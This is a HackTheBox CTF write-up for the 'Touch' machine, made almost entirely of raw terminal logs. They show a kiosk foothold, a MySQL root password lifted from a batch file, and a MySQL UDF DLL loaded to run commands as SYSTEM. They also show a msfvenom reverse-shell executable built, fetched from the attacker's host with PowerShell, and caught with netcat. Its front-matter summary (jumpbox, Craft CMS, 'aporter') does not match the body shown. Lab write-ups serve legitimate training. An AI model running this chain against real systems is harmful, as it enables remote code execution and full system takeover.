---
title: HackTheBox — Touch
author: NeoVirex
categories: [CTF]
tags: [CTF, HTB]
date: 2026-11-06
render_with_liquid: false
media_subpath: /images/hackthebox/hackthebox_Touch
image:
  path: room.png

description: "I followed the path from the RDP jumpbox to the internal Craft CMS portal, then used the portal foothold to reach `aporter` and root."
---


![alt text](img-1.png)
```
~ ✗ curl -siv http://touch.htb:8443/api/status
* Host touch.htb:8443 was resolved.
* IPv6: (none)
* IPv4: 10.129.6.103
*   Trying 10.129.6.103:8443...
* Established connection to touch.htb (10.129.6.103 port 8443) from 10.10.16.118 port 52186 
* using HTTP/1.x
> GET /api/status HTTP/1.1
> Host: touch.htb:8443
> User-Agent: curl/8.20.0
> Accept: */*
> 
* Request completely sent off
< HTTP/1.1 200 OK
HTTP/1.1 200 OK
< Transfer-Encoding: chunked
Transfer-Encoding: chunked
< Content-Type: application/json
Content-Type: application/json
< Server: Microsoft-HTTPAPI/2.0
Server: Microsoft-HTTPAPI/2.0
< Access-Control-Allow-Origin: *
Access-Control-Allow-Origin: *
< Access-Control-Allow-Methods: GET, POST, PUT, OPTIONS
Access-Control-Allow-Methods: GET, POST, PUT, OPTIONS
< Access-Control-Allow-Headers: Content-Type
Access-Control-Allow-Headers: Content-Type
< Date: Sun, 18 Oct 2026 08:58:16 GMT
Date: Sun, 18 Oct 2026 08:58:16 GMT
< 

* Connection #0 to host touch.htb:8443 left intact
{"device":"Nexion DeviceHub DH-100","serial":"NX-DH-2024-B7042","firmware":"1.4.2","status":"online","uptime":32297}                                                        
~ ❯ 
```

CVE specifically for firmware `1.4.2`

Try the default password
NX-DH-2024-B7042

![img-2.png](img-2.png)



| Serial     | NX-SR-2024-0042 |
| ---------- | --------------- |
| Firmware   | 4.2.1           |
| Connection | USB 3.0         |
| Status     | online          |
| Username   | KioskUser hide  |
| Password   | K!0sk2026# hide |




```

C:\Users\KioskUser\Downloads>ls
ls
'ls' is not recognized as an internal or external command,
operable program or batch file.

C:\Users\KioskUser\Downloads>getuid
sysinfo
shellgetuid

'getuid' is not recognized as an internal or external command,
operable program or batch file.

C:\Users\KioskUser\Downloads>sysinfo
'sysinfo' is not recognized as an internal or external command,
operable program or batch file.

C:\Users\KioskUser\Downloads>shell

C:\Users\KioskUser\Downloads>powershell -NoProfile -Command "whoami /all; Get-CimInstance Win32_Service | Where-Object { $_.Name -match 'MySQL' -or $_.PathName -match 'mysqld' } | Format-List Name,State,StartName,PathName; Get-ChildItem 'C:\ProgramData' -Force; icacls 'C:\MySQL\lib\plugin'; Get-Content 'C:\ProgramData\HTB Airways\refresh-dates.bat' -ErrorAction SilentlyContinue"
powershell -NoProfile -Command "whoami /all; Get-CimInstance Win32_Service | Where-Object { $_.Name -match 'MySQL' -or $_.PathName -match 'mysqld' } | Format-List Name,State,StartName,PathName; Get-ChildItem 'C:\ProgramData' -Force; icacls 'C:\MySQL\lib\plugin'; Get-Content 'C:\ProgramData\HTB Airways\refresh-dates.bat' -ErrorAction SilentlyContinue"

USER INFORMATION
----------------

User Name           SID                                           
=================== ==============================================
kiosk-042\kioskuser S-1-5-21-2554513647-1216688035-3073314765-1002


GROUP INFORMATION
-----------------

Group Name                             Type             SID                                            Attributes                                        
====================================== ================ ============================================== ==================================================
Everyone                               Well-known group S-1-1-0                                        Mandatory group, Enabled by default, Enabled group
KIOSK-042\Printer Administrators       Alias            S-1-5-21-2554513647-1216688035-3073314765-1003 Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Desktop Users           Alias            S-1-5-32-555                                   Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                          Alias            S-1-5-32-545                                   Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\INTERACTIVE               Well-known group S-1-5-4                                        Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                          Well-known group S-1-2-1                                        Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users       Well-known group S-1-5-11                                       Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization         Well-known group S-1-5-15                                       Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account             Well-known group S-1-5-113                                      Mandatory group, Enabled by default, Enabled group
LOCAL                                  Well-known group S-1-2-0                                        Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication       Well-known group S-1-5-64-10                                    Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level Label            S-1-16-8192                                                                                      


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                          State   
============================= ==================================== ========
SeChangeNotifyPrivilege       Bypass traverse checking             Enabled 
SeUndockPrivilege             Remove computer from docking station Disabled
SeIncreaseWorkingSetPrivilege Increase a process working set       Disabled
SeTimeZonePrivilege           Change the time zone                 Disabled



Name      : MySQL80
State     : Running
StartName : LocalSystem
PathName  : C:\MySQL\bin\mysqld.exe --defaults-file=C:\MySQL\my.ini MySQL80

    Directory: C:\ProgramData


Mode                 LastWriteTime         Length Name                                                           
----                 -------------         ------ ----                                                           
d--hsl         7/16/2025  11:27 PM                Application Data                                               
d--hsl         7/16/2025  11:27 PM                Desktop                                                        
d--hsl         7/16/2025  11:27 PM                Documents                                                      
d-----          4/4/2026  11:15 PM                HTB Airways                                                    
d---s-         9/15/2026   3:27 PM                Microsoft                                                      
d-----          4/4/2026  11:55 PM                Nexion                                                         
d-----          4/4/2026   7:31 AM                Package Cache                                                  
d-----         9/15/2026   3:44 PM                Packages                                                       
d-----         7/16/2025  11:36 PM                regid.1991-06.com.microsoft                                    
d-----          4/1/2024  12:26 AM                SoftwareDistribution                                           
d-----          4/1/2024   1:03 AM                ssh                                                            
d--hsl         7/16/2025  11:27 PM                Start Menu                                                     
d--hsl         7/16/2025  11:27 PM                Templates                                                      
d-----         9/24/2026  10:52 AM                USOPrivate                                                     
d-----          4/1/2024  12:26 AM                USOShared                                                      
d-----         7/16/2025  11:40 PM                VMware                                                         
-a----          4/4/2026   6:47 AM            122 htb-backend.bat                                                
-a----          4/4/2026   6:47 AM            140 htb-frontend.bat                                               
-a----         9/24/2026   1:14 PM           1336 KioskStartup.bat                                               
-a----          4/4/2026  10:39 AM            121 NexionPrinter.bat                                              
-a----          4/4/2026  10:51 AM             24 pwned.txt                                                      
C:\MySQL\lib\plugin BUILTIN\Administrators:(I)(OI)(CI)(F)
                    NT AUTHORITY\SYSTEM:(I)(OI)(CI)(F)
                    BUILTIN\Users:(I)(OI)(CI)(RX)
                    NT AUTHORITY\Authenticated Users:(I)(M)
                    NT AUTHORITY\Authenticated Users:(I)(OI)(CI)(IO)(M)

Successfully processed 1 files; Failed processing 0 files
@echo off
C:\MySQL\bin\mysql.exe -u root -pHTB@irw4ys_DB!2026 < "C:\ProgramData\HTB Airways\refresh-dates.sql" 2>nul

C:\Users\KioskUser\Downloads>
```




```
…/machines/Touch ✗ nc -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.16.118] from (UNKNOWN) [10.129.6.103] 55285
Microsoft Windows [Version 10.0.26100.9457]
(c) Microsoft Corporation. All rights reserved.

C:\Users\KioskUser\Downloads>cd ..
cd ..

C' is not recognized as an internal or external command,
operable program or batch file.

C:\Users\KioskUser>cd ..
cd ..

C:\Users>ls
ls
'ls' is not recognized as an internal or external command,
operable program or batch file.

C:\Users>cd ..
cd ..

C:\>cd C:\ProgramData     
cd C:\ProgramData

C:\ProgramData>ls
ls
'ls' is not recognized as an internal or external command,
operable program or batch file.

C:\ProgramData>dir
dir
 Volume in drive C has no label.
 Volume Serial Number is 9B34-EFD9

 Directory of C:\ProgramData

04/04/2026  11:15 PM    <DIR>          HTB Airways
04/04/2026  06:47 AM               122 htb-backend.bat
04/04/2026  06:47 AM               140 htb-frontend.bat
09/24/2026  01:14 PM             1,336 KioskStartup.bat
04/04/2026  11:55 PM    <DIR>          Nexion
04/04/2026  10:39 AM               121 NexionPrinter.bat
04/04/2026  07:31 AM    <DIR>          Package Cache
09/15/2026  03:44 PM    <DIR>          Packages
04/04/2026  10:51 AM                24 pwned.txt
07/16/2025  11:36 PM    <DIR>          regid.1991-06.com.microsoft
04/01/2024  12:26 AM    <DIR>          SoftwareDistribution
04/01/2024  01:03 AM    <DIR>          ssh
09/24/2026  10:52 AM    <DIR>          USOPrivate
04/01/2024  12:26 AM    <DIR>          USOShared
07/16/2025  11:40 PM    <DIR>          VMware
               5 File(s)          1,743 bytes
              10 Dir(s)   8,631,619,584 bytes free

C:\ProgramData>type pwned.txt
type pwned.txt
SYSTEM: DESKTOP-TH78LPV$
C:\ProgramData>C:\MySQL\bin\mysql.exe -h 127.0.0.1 -u root -p
C:\MySQL\bin\mysql.exe -h 127.0.0.1 -u root -p


^C
                                                                                                                 
…/machines/Touch ✗ nc -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.16.118] from (UNKNOWN) [10.129.6.103] 55286
Microsoft Windows [Version 10.0.26100.9457]
(c) Microsoft Corporation. All rights reserved.

C:\Users\KioskUser\Downloads>C:\MySQL\bin\mysql.exe -h 127.0.0.1 -u root -pHTB@irw4ys_DB!2026 -e "SELECT USER(), @@plugin_dir; SHOW VARIABLES LIKE 'secure_file_priv';"
C:\MySQL\bin\mysql.exe -h 127.0.0.1 -u root -pHTB@irw4ys_DB!2026 -e "SELECT USER(), @@plugin_dir; SHOW VARIABLES LIKE 'secure_file_priv';"
mysql: [Warning] Using a password on the command line interface can be insecure.
USER()	@@plugin_dir
root@localhost	C:\\MySQL\\lib\\plugin\\
Variable_name	Value
secure_file_priv	NULL

C:\Users\KioskUser\Downloads>C:\MySQL\bin\mysql.exe -h 127.0.0.1 -u root -pYOUR_DB_PASSWORD -e "SELECT VERSION(); SHOW GRANTS FOR CURRENT_USER(); SELECT name, ret, dl, type FROM mysql.func;"
C:\MySQL\bin\mysql.exe -h 127.0.0.1 -u root -pYOUR_DB_PASSWORD -e "SELECT VERSION(); SHOW GRANTS FOR CURRENT_USER(); SELECT name, ret, dl, type FROM mysql.func;"
mysql: [Warning] Using a password on the command line interface can be insecure.
ERROR 1045 (28000): Access denied for user 'root'@'localhost' (using password: YES)

C:\Users\KioskUser\Downloads>

C:\Users\KioskUser\Downloads>C:\MySQL\bin\mysql.exe -h 127.0.0.1 -u root -pHTB@irw4ys_DB!2026 -e "SELECT VERSION(); SHOW GRANTS FOR CURRENT_USER(); SELECT name, ret, dl, type FROM mysql.func;"
C:\MySQL\bin\mysql.exe -h 127.0.0.1 -u root -pHTB@irw4ys_DB!2026 -e "SELECT VERSION(); SHOW GRANTS FOR CURRENT_USER(); SELECT name, ret, dl, type FROM mysql.func;"
mysql: [Warning] Using a password on the command line interface can be insecure.
VERSION()
8.0.42
Grants for root@localhost
GRANT SELECT, INSERT, UPDATE, DELETE, CREATE, DROP, RELOAD, SHUTDOWN, PROCESS, FILE, REFERENCES, INDEX, ALTER, SHOW DATABASES, SUPER, CREATE TEMPORARY TABLES, LOCK TABLES, EXECUTE, REPLICATION SLAVE, REPLICATION CLIENT, CREATE VIEW, SHOW VIEW, CREATE ROUTINE, ALTER ROUTINE, CREATE USER, EVENT, TRIGGER, CREATE TABLESPACE, CREATE ROLE, DROP ROLE ON *.* TO `root`@`localhost` WITH GRANT OPTION
GRANT APPLICATION_PASSWORD_ADMIN,AUDIT_ABORT_EXEMPT,AUDIT_ADMIN,AUTHENTICATION_POLICY_ADMIN,BACKUP_ADMIN,BINLOG_ADMIN,BINLOG_ENCRYPTION_ADMIN,CLONE_ADMIN,CONNECTION_ADMIN,ENCRYPTION_KEY_ADMIN,FIREWALL_EXEMPT,FLUSH_OPTIMIZER_COSTS,FLUSH_STATUS,FLUSH_TABLES,FLUSH_USER_RESOURCES,GROUP_REPLICATION_ADMIN,GROUP_REPLICATION_STREAM,INNODB_REDO_LOG_ARCHIVE,INNODB_REDO_LOG_ENABLE,PASSWORDLESS_USER_ADMIN,PERSIST_RO_VARIABLES_ADMIN,REPLICATION_APPLIER,REPLICATION_SLAVE_ADMIN,RESOURCE_GROUP_ADMIN,RESOURCE_GROUP_USER,ROLE_ADMIN,SENSITIVE_VARIABLES_OBSERVER,SERVICE_CONNECTION_ADMIN,SESSION_VARIABLES_ADMIN,SET_USER_ID,SHOW_ROUTINE,SYSTEM_USER,SYSTEM_VARIABLES_ADMIN,TABLE_ENCRYPTION_ADMIN,TELEMETRY_LOG_ADMIN,XA_RECOVER_ADMIN ON *.* TO `root`@`localhost` WITH GRANT OPTION
GRANT PROXY ON ``@`` TO `root`@`localhost` WITH GRANT OPTION

C:\Users\KioskUser\Downloads>

C:\Users\KioskUser\Downloads>powershell -NoProfile -Command "Invoke-WebRequest -UseBasicParsing 'http://10.10.16.118:8000/lib_mysqludf_sys_64.dll' -OutFile 'C:\MySQL\lib\plugin\lib_mysqludf_sys_64.dll'; Get-Item 'C:\MySQL\lib\plugin\lib_mysqludf_sys_64.dll' | Select-Object FullName,Length"
powershell -NoProfile -Command "Invoke-WebRequest -UseBasicParsing 'http://10.10.16.118:8000/lib_mysqludf_sys_64.dll' -OutFile 'C:\MySQL\lib\plugin\lib_mysqludf_sys_64.dll'; Get-Item 'C:\MySQL\lib\plugin\lib_mysqludf_sys_64.dll' | Select-Object FullName,Length"

FullName                                    Length
--------                                    ------
C:\MySQL\lib\plugin\lib_mysqludf_sys_64.dll   7168



C:\Users\KioskUser\Downloads>C:\MySQL\bin\mysql.exe -h 127.0.0.1 -u root -pHTB@irw4ys_DB!2026 -e "CREATE FUNCTION sys_eval RETURNS STRING SONAME 'lib_mysqludf_sys_64.dll'; SELECT sys_eval('whoami');"
C:\MySQL\bin\mysql.exe -h 127.0.0.1 -u root -pHTB@irw4ys_DB!2026 -e "CREATE FUNCTION sys_eval RETURNS STRING SONAME 'lib_mysqludf_sys_64.dll'; SELECT sys_eval('whoami');"
mysql: [Warning] Using a password on the command line interface can be insecure.
sys_eval('whoami')
nt authority\\system

C:\Users\KioskUser\Downloads>powershell -NoProfile -Command "Invoke-WebRequest -UseBasicParsing 'http://10.10.16.118:8001/system.exe' -OutFile 'C:\MySQL\lib\plugin\system.exe'; Get-Item 'C:\MySQL\lib\plugin\system.exe' | Select-Object FullName,Length"
powershell -NoProfile -Command "Invoke-WebRequest -UseBasicParsing 'http://10.10.16.118:8001/system.exe' -OutFile 'C:\MySQL\lib\plugin\system.exe'; Get-Item 'C:\MySQL\lib\plugin\system.exe' | Select-Object FullName,Length"

FullName                       Length
--------                       ------
C:\MySQL\lib\plugin\system.exe   7680

C:\Users\KioskUser\Downloads>C:\MySQL\bin\mysql.exe -h 127.0.0.1 -u root -pHTB@irw4ys_DB!2026 -e "SELECT sys_eval('start C:/MySQL/lib/plugin/system.exe');"
C:\MySQL\bin\mysql.exe -h 127.0.0.1 -u root -pHTB@irw4ys_DB!2026 -e "SELECT sys_eval('start C:/MySQL/lib/plugin/system.exe');"
mysql: [Warning] Using a password on the command line interface can be insecure.
```

```
/tmp ❯ cd ~/upload-host/uploads/
                                                        
…/upload-host/uploads ❯ ls
47c2ce0c914649c49883edd49eccb1fc.txt
                                                        
…/upload-host/uploads ❯ cat 47c2ce0c914649c49883edd49eccb1fc.txt 
4a735d49a0316fc4c40065a3b7dc828f                                                        
…/upload-host/uploads ❯ cat 548f7647646c410faf167b1a42f49b75.txt 
PS C:\Users\KioskUser\Downloads> $ErrorActionPreference='Stop'; Set-ExecutionPolicy -Scope Process Bypass -Force; $u='https://raw.githubusercontent.com/peass-ng/PEASS-ng/master/winPEAS/winPEASps1/winPEAS.ps1'; $p="$env:TEMP\winPEAS.ps1"; $o="$env:TEMP\winPEAS-full.txt"; [Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; (New-Object Net.WebClient).DownloadFile($u,$p); & $p -FullCheck 2>&1 | Tee-Object -FilePath $o; Write-Host "Report saved to: $o"
Exception calling "DownloadFile" with "2" argument(s): "The
remote name could not be resolved: 'raw.githubusercontent.com'"
At line:1 char:318
+ ... lType]::Tls12; (New-Object
Net.WebClient).DownloadFile($u,$p); & $p - ...
+
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
    + CategoryInfo          : NotSpecified: (:) [], ParentConta
   insErrorRecordException
    + FullyQualifiedErrorId : WebException

PS C:\Users\KioskUser\Downloads>                                                        
…/upload-host/uploads ❯ 
                                                        
…/upload-host/uploads ❯ cd ..                    
                                                        
~/upload-host ❯ ls
public  server.py  upload.key  uploads
                                                        
~/upload-host ❯ cd uploads 
                                                        
…/upload-host/uploads ❯ ls
47c2ce0c914649c49883edd49eccb1fc.txt
548f7647646c410faf167b1a42f49b75.txt
                                                        
…/upload-host/uploads ❯ htb
                                                        
…/ctf/htb ❯ cd machines/Touch
                                                        
…/machines/Touch ❯ ls
 2026-10-16_21-56.png
 2026-10-16_22-21.png
 hi.html
 index.html
'Pasted image 20261015215114.png'
'Pasted image 20261016215235.png'
 rustscan-port.txt
 Touch.md
 Untitled.md
                                                        
…/machines/Touch ❯ curl -fL https://raw.githubuserconten
t.com/peass-ng/PEASS-ng/master/winPEAS/winPEASps1/winPEAS.ps1 -o winPEAS.ps1
  % Total    % Received % Xferd  Average Speed  Time    Time    Time   Current
                                 Dload  Upload  Total   Spent   Left   Speed
  0      0   0      0   0      0      0      0          100 112.5k 100 112.5k   0      0  86943      0   00:01  100 112.5k 100 112.5k   0      0  86929      0   00:01  100 112.5k 100 112.5k   0      0  86912      0   00:01   00:01              0
                                                        
…/machines/Touch ❯ ls
 2026-10-16_21-56.png
 2026-10-16_22-21.png
 hi.html
 index.html
'Pasted image 20261015215114.png'
'Pasted image 20261016215235.png'
 rustscan-port.txt
 Touch.md
 Untitled.md
 winPEAS.ps1
                                                        
…/machines/Touch ❯ nano index.html              
                                                        
…/machines/Touch ❯ python3 -m http.server 8080
Serving HTTP on 0.0.0.0 port 8080 (http://0.0.0.0:8080/) ...
^C
Keyboard interrupt received, exiting.
                                                        
…/machines/Touch ❯ rm index.html          
                                                        
…/machines/Touch ❯ nano index.html            
                                                        
…/machines/Touch ❯ python3 -m http.server 8080
Serving HTTP on 0.0.0.0 port 8080 (http://0.0.0.0:8080/) ...
10.129.6.103 - - [16/Oct/2026 22:47:03] "GET /index.html HTTP/1.1" 200 -
10.129.6.103 - - [16/Oct/2026 22:47:03] code 404, message File not found
10.129.6.103 - - [16/Oct/2026 22:47:03] "GET /favicon.ico HTTP/1.1" 404 -
10.129.6.103 - - [16/Oct/2026 22:47:19] "GET /winPEAS.ps1 HTTP/1.1" 200 -
^C
Keyboard interrupt received, exiting.
                                                        
…/machines/Touch ❯ ls
 2026-10-16_21-56.png
 2026-10-16_22-21.png
 hi.html
 index.html
'Pasted image 20261015215114.png'
'Pasted image 20261016215235.png'
 rustscan-port.txt
 Touch.md
 Untitled.md
 winPEAS.ps1
                                                        
…/machines/Touch ❯ nano index.html
                                                        
…/machines/Touch ❯ python3 -m http.server 8080
Serving HTTP on 0.0.0.0 port 8080 (http://0.0.0.0:8080/) ...
10.129.6.103 - - [16/Oct/2026 22:52:29] "GET /index.html HTTP/1.1" 200 -
^C
Keyboard interrupt received, exiting.
                                                        
…/machines/Touch ❯ nano index.html            
                                                        
…/machines/Touch ❯ python3 -m http.server 8080
Serving HTTP on 0.0.0.0 port 8080 (http://0.0.0.0:8080/) ...
10.129.6.103 - - [16/Oct/2026 22:53:38] "GET /index.html HTTP/1.1" 200 -
^[[A^[[B10.129.6.103 - - [16/Oct/2026 22:56:19] "GET /shell.exe HTTP/1.1" 200 -
^C
Keyboard interrupt received, exiting.
                                                        
…/machines/Touch ❯ nano re-shell.txt     
                                                        
…/machines/Touch ❯ ls -l /usr/share/metasploit-framework/data/exploits/mysql/lib_mysqludf_sys_64.dll
-rwxr-xr-x 1 root root 7168 May 26 08:02 /usr/share/metasploit-framework/data/exploits/mysql/lib_mysqludf_sys_64.dll
                                                        
…/machines/Touch ❯ cd /usr/share/metasploit-framework/data/exploits/mysql && python3 -m http.server 8000 --bind 
0.0.0.0
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
10.129.6.103 - - [16/Oct/2026 23:05:11] "GET /lib_mysqludf_sys_64.dll HTTP/1.1" 200 -
^C
Keyboard interrupt received, exiting.
                                                        
…/exploits/mysql ❯ msfvenom -p windows/x64/shell_reverse
_tcp LHOST=10.10.16.118 LPORT=4445 -f exe -o system.exe
                                                        
…/exploits/mysql ✗ htb
                                                        
…/ctf/htb ❯ cd machines/Touch
                                                        
…/machines/Touch ❯ msfvenom -p windows/x64/shell_reverse
_tcp LHOST=10.10.16.118 LPORT=4445 -f exe -o system.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 460 bytes
Final size of exe file: 7680 bytes
Saved as: system.exe
                                                        
…/machines/Touch ❯ python3 -m http.server 8001 --bind 0.
0.0.0
Serving HTTP on 0.0.0.0 port 8001 (http://0.0.0.0:8001/) ...
10.129.6.103 - - [16/Oct/2026 23:07:49] "GET /system.exe HTTP/1.1" 200 -
```

```
~ ❯ nc -lvnp 4445
listening on [any] 4445 ...
connect to [10.10.16.118] from (UNKNOWN) [10.129.6.103] 55294
Microsoft Windows [Version 10.0.26100.9457]
(c) Microsoft Corporation. All rights reserved.

C:\MySQL\data>whoami
whoami
nt authority\system

C:\MySQL\data>ls
ls
'ls' is not recognized as an internal or external command,
operable program or batch file.

C:\MySQL\data>dir
dir
 Volume in drive C has no label.
 Volume Serial Number is 9B34-EFD9

 Directory of C:\MySQL\data

10/18/2026  01:46 AM    <DIR>          .
04/04/2026  02:34 PM    <DIR>          ..
09/30/2026  01:39 PM           196,608 #ib_16384_0.dblwr
04/04/2026  05:32 PM         8,585,216 #ib_16384_1.dblwr
10/18/2026  01:46 AM    <DIR>          #innodb_redo
10/18/2026  01:46 AM    <DIR>          #innodb_temp
04/04/2026  02:35 PM                56 auto.cnf
09/24/2026  01:15 PM               180 binlog.000063
09/24/2026  02:47 PM               180 binlog.000064
09/25/2026  04:12 PM             4,264 binlog.000065
09/30/2026  11:25 AM               180 binlog.000066
09/30/2026  11:43 AM               180 binlog.000067
09/30/2026  12:06 PM               180 binlog.000068
09/30/2026  12:24 PM               180 binlog.000069
09/30/2026  01:01 PM               180 binlog.000070
09/30/2026  01:24 PM               180 binlog.000071
10/18/2026  01:46 AM               157 binlog.000072
10/18/2026  03:14 AM            11,082 binlog.000073
10/18/2026  01:46 AM               176 binlog.index
04/04/2026  02:35 PM             1,705 ca-key.pem
04/04/2026  02:35 PM             1,112 ca.pem
04/04/2026  02:35 PM             1,112 client-cert.pem
04/04/2026  02:35 PM             1,705 client-key.pem
04/04/2026  02:50 PM    <DIR>          htb_airways
10/18/2026  03:14 AM        12,582,912 ibdata1
10/18/2026  01:46 AM        12,582,912 ibtmp1
09/30/2026  01:24 PM             4,364 ib_buffer_pool
10/18/2026  01:46 AM                 5 KIOSK-042.pid
04/04/2026  02:35 PM    <DIR>          mysql
10/18/2026  01:46 AM           120,272 mysql-error.log
10/18/2026  03:14 AM        27,262,976 mysql.ibd
04/04/2026  07:01 PM    <DIR>          nexion_devices
04/04/2026  02:35 PM    <DIR>          performance_schema
04/04/2026  02:35 PM             1,705 private_key.pem
04/04/2026  02:35 PM               452 public_key.pem
04/04/2026  02:35 PM             1,112 server-cert.pem
04/04/2026  02:35 PM             1,705 server-key.pem
04/04/2026  02:35 PM    <DIR>          sys
10/18/2026  03:14 AM        16,777,216 undo_001
10/18/2026  02:36 AM        16,777,216 undo_002
              31 File(s)     94,917,480 bytes
               9 Dir(s)   8,626,032,640 bytes free

C:\MySQL\data>type C:\Users\Administrator\Desktop\root.txt
type C:\Users\Administrator\Desktop\root.txt
b1db489a[....]d366f09a2c3

C:\MySQL\data>dir C:\Users /a
dir C:\Users /a
 Volume in drive C has no label.
 Volume Serial Number is 9B34-EFD9

 Directory of C:\Users

04/04/2026  06:56 AM    <DIR>          .
09/30/2026  12:03 PM    <DIR>          ..
04/04/2026  11:15 PM    <DIR>          Administrator
04/01/2024  12:33 AM    <SYMLINKD>     All Users [C:\ProgramData]
07/16/2025  11:27 PM    <DIR>          Default
04/01/2024  12:33 AM    <JUNCTION>     Default User [C:\Users\Default]
04/01/2024  12:24 AM               174 desktop.ini
09/10/2026  11:36 AM    <DIR>          KioskUser
07/16/2025  11:32 PM    <DIR>          Public
               1 File(s)            174 bytes
               8 Dir(s)   8,625,729,536 bytes free

C:\MySQL\data>
```

